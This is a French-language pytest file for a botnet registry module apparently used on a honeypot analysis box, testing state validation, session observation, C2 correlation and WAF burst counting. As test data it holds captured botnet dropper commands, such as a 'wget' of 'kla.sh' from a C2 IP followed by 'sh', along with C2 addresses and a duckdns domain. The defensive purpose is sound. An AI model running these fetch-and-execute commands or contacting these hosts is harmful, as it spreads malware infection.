# SPDX-License-Identifier: LicenseRef-CMSD-1.0
# Copyright (c) 2026 CyberMind — Gérald Kerma <devel@cybermind.fr>
# Source-Disclosed License — All rights reserved except as expressly granted.
# See LICENCE-CMSD-1.0.md for terms.
"""Registre des botnets côté box d'analyse (#4713) : état reçu du banc, observation des morts, corrélations."""
import json
from datetime import datetime, timezone

from sas_analyse import botnets as bt

T0 = datetime(2026, 12, 14, 8, 0, tzinfo=timezone.utc)
MORT = {"cle": "b-22a1136c3a7a", "etat": "mort", "c2": ["85.11.167.109:25565"], "noms": [], "ordres": []}
VIF = {"cle": "b-a617d9f24123", "etat": "attaquant", "c2": ["196.251.69.197:443"], "noms": ["ordercatgo.duckdns.org"],
       "ordres": ["2026-12-14T07:19:44Z"]}


def test_resume_valide():
    assert bt.resume_valide(VIF) == VIF
    assert bt.resume_valide({**VIF, "etat": "zombie"}) is None
    assert bt.resume_valide({**VIF, "cle": "../x"}) is None
    assert bt.resume_valide({**VIF, "c2": ["pas une adresse"]})["c2"] == []


def test_integrer_et_relire(tmp_path):
    bt.integrer(tmp_path, "a" * 64, VIF, T0)
    bt.integrer(tmp_path, "s-123", VIF, T0)
    r = bt.charger(tmp_path)["botnets"][VIF["cle"]]
    assert r["etat"] == "attaquant" and r["elements"] == ["a" * 64, "s-123"]


def test_observer_compte_et_ecart(tmp_path):
    bt.integrer(tmp_path, "a" * 64, MORT, T0)
    bt.integrer(tmp_path, "b" * 64, VIF, T0)
    vus = []
    cmds = [{"commande": "cd /tmp; wget http://85.11.167.109/bins/kla.sh; sh kla.sh"}]
    assert bt.observer(tmp_path, "sess1", cmds, lambda *a, **k: vus.append((a, k)), ecart=False, maintenant=T0) is False
    assert vus[0][0][0] == "sas_banc_ecart_observation" and vus[0][1]["botnet"] == MORT["cle"]
    assert bt.observer(tmp_path, "sess2", cmds, lambda *a, **k: None, ecart=True, maintenant=T0) is True
    assert bt.charger(tmp_path)["botnets"][MORT["cle"]]["telnet"]["sessions"] == 2


def test_observer_vivant_jamais_ecarte(tmp_path):
    bt.integrer(tmp_path, "b" * 64, VIF, T0)
    cmds = [{"commande": "wget http://ordercatgo.duckdns.org/x"}]
    assert bt.observer(tmp_path, "s", cmds, lambda *a, **k: None, ecart=True, maintenant=T0) is False
    assert bt.charger(tmp_path)["botnets"][VIF["cle"]]["telnet"]["sessions"] == 1


def test_observer_sans_lien(tmp_path):
    bt.integrer(tmp_path, "a" * 64, MORT, T0)
    assert bt.observer(tmp_path, "s", [{"commande": "uname -a"}], lambda *a, **k: None, ecart=True, maintenant=T0) is False


def test_rafales_waf(tmp_path):
    log = tmp_path / "waf-threats.log"
    lignes = [{"timestamp": "2026-12-14T08:20:10+01:00", "client_ip": f"203.0.113.{i}", "category": "scan"} for i in range(5)]
    lignes.append({"timestamp": "2026-12-14T09:00:00+01:00", "client_ip": "198.51.100.1", "category": "scan"})
    log.write_text("".join(json.dumps(x) + "\n" for x in lignes) + "pas du json\n")
    r = bt.rafales(log, "2026-12-14T07:19:44Z")
    assert r == {"t": "2026-12-14T07:19:44Z", "evenements": 5, "sources": 5, "confiance": "temporelle"}


def test_charger_corrompu(tmp_path):
    (tmp_path / bt.REGISTRE).write_text("{x")
    assert bt.charger(tmp_path)["botnets"] == {}


def test_api_rapport_accepte_botnet_et_ancien(tmp_path):
    from sas_analyse import botnets as b2
    assert b2.resume_valide({"cle": "b-0123456789ab", "etat": "vivant"}) == {"cle": "b-0123456789ab", "etat": "vivant",
                                                                            "c2": [], "noms": [], "ordres": []}
